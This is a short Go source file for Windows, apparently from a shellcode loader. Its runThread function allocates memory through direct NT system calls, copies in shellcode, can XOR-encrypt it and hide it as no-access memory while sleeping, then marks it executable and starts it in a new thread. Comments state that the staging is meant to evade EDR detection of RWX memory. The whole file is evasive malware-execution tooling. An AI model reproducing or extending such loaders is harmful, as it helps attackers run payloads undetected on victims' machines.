//go:build windows

package runner

// runThread is the default execution technique:
//   NtAllocateVirtualMemory(RW) → copy → optional sleep obfuscation
//   → NtProtectVirtualMemory(RX) → NtCreateThreadEx → NtWaitForSingleObject
//
// Memory never has RWX permissions simultaneously — write and execute are
// staged in two separate NtProtect calls. This defeats the common EDR heuristic
// that flags any memory region with both write and execute permissions.
func runThread(sc []byte, sleepSecs int) error {
	size := uintptr(len(sc))

	addr, err := allocRW(sc)
	if err != nil {
		return err
	}

	// Optional: XOR-encrypt shellcode + PAGE_NOACCESS during sleep.
	// After sleepObfuscate returns, memory is back to RW with plaintext shellcode.
	if sleepSecs > 0 {
		sleepObfuscate(addr, size, sleepSecs)
	}

	if err := makeRX(addr, size); err != nil {
		return err
	}

	return execThread(addr)
}
